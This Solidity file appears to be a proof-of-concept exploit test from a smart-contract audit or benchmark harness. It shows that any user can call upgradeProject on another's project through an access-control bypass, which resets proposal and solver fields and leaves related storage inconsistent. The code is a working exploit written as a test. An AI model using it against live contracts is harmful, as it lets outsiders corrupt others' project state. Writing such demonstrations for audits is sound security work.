// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(user);
        bytes32 reqID = blueprint.createProjectIDAndProposalRequest(
            pid, "base64RecParam", "https://server.example"
        );

        (address solverBefore, bytes32 propBefore, bytes32[] memory depBefore) =
            blueprint.getProjectInfo(pid);
        assertEq(propBefore, reqID, "proposal not populated");
        assertEq(solverBefore, address(0), "solver not dummy");
        assertEq(depBefore.length, 0, "unexpected deployment list");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solverAfter, bytes32 propAfter, bytes32[] memory depAfter) =
            blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "requestProposalID not reset");
        assertEq(solverAfter, address(0), "proposedSolverAddr not reset");
        assertEq(depAfter.length, 0, "deployment list changed");

        // Related storage is left unchanged, demonstrating data corruption.
        assertEq(blueprint.getLatestProposalRequestID(user), reqID, "related storage changed");
    }
}
